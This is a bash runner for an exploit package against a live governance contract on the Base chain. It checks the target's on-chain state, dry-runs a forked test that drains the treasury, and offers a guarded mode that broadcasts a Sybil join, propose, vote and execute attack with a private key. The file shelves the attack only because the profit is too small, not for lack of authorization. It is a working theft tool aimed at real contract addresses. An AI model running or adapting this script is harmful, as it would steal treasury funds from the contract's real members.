#!/usr/bin/env bash
# EX-147 templ.fun sproto-studio Democracy Sybil governance path (Base chainId 8453).
# Verdict NO-GO (profit < $5, 3-day maturity, live proposal 2 race); package kept for audit/reproducibility.
# Default: read-only fork dry-run (NO broadcast, NO key required).
# Broadcast is guarded by CONFIRM_BROADCAST=YES_BROADCAST_EX-147 + PRIVATE_KEY + PHASE=1|2 + --broadcast.
set -euo pipefail
cd "$(dirname "$0")"

EXPECTED_CHAIN_ID=8453
TEMPL=0xFF031AbA4aCEa7ad14cF963194AaB3E9b77415F5
TREASURY=0x43b39Ab02AB44ff48Fcd5946aD564c1f469089Bd
GOV=0xFc2D3D067196E9D743cF06AA8898fa7d66CfF3d8
BITCOIN=0x2a06A17CBC6d0032Cac2c6696DA90f29D39a1a29
PIN_BLOCK="${PIN_BLOCK:-74786291}"
MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; elif [[ "${1:-}" == "--dry-run" || -z "${1:-}" ]]; then MODE="dry-run"; else echo "usage: $0 [--dry-run|--broadcast]"; exit 2; fi

if [[ -z "${RPC_URL:-}" ]]; then
  if [[ "$MODE" == "dry-run" ]]; then RPC_URL="https://base-rpc.publicnode.com"; else echo "ABORT: set RPC_URL to a Base RPC." >&2; exit 1; fi
fi
abort(){ echo "ABORT: $*" >&2; exit 1; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "$EXPECTED_CHAIN_ID" ]] || abort "wrong chain id $CHAIN_ID (expected $EXPECTED_CHAIN_ID)"

MEMBERS="$(cast call "$TEMPL" "memberCount()(uint64)" --rpc-url "$RPC_URL" | awk '{print $1}')"
ENTRY="$(cast call "$TEMPL" "entryFee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')"
TREAS_BAL="$(cast call "$BITCOIN" "balanceOf(address)(uint256)" "$TREASURY" --rpc-url "$RPC_URL" | awk '{print $1}')"
PROP2="$(cast call "$GOV" "state(uint256)(uint8)" 2 --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "chain=$CHAIN_ID templ=$TEMPL memberCount=$MEMBERS entryFee=$ENTRY treasury_btc=$TREAS_BAL proposal2_state=$PROP2"
[[ "$MEMBERS" == "3" ]] || abort "memberCount != 3 (state changed; re-derive)"
[[ "$ENTRY" == "10100000000" ]] || abort "entryFee != 101 BITCOIN"
[[ "$TREAS_BAL" == "40260000000" ]] || abort "treasury BITCOIN balance != 402.6 (state changed)"
if [[ "$PROP2" != "2" ]]; then echo "WARN: live proposal 2 state=$PROP2 (was Succeeded=2); re-check race assumptions"; fi

if [[ "$MODE" == "dry-run" ]]; then
  echo "=== EX-147 DRY RUN (fork proof only; no tx signed/broadcast) pin=$PIN_BLOCK ==="
  forge test --match-test testOrchestratorDrainsTreasury -vv
  echo "=== EX-147 DRY RUN COMPLETE: no transaction signed or broadcast; verdict remains NO-GO ==="
else
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX-147" ]] || abort "set CONFIRM_BROADCAST=YES_BROADCAST_EX-147 to authorize broadcast"
  [[ -n "${PRIVATE_KEY:-}" ]] || abort "PRIVATE_KEY env required for broadcast (never put it in a file)"
  [[ -n "${PHASE:-}" ]] || abort "set PHASE=1 (prepare/join/propose/vote) or PHASE=2 (execute/claim after 3 days)"
  echo "=== EX-147 BROADCAST phase=$PHASE chain=$CHAIN_ID (verdict NO-GO; verify economics before proceeding) ==="
  forge script script/Exploit.s.sol:ExploitScript --rpc-url "$RPC_URL" --broadcast -vvv
fi
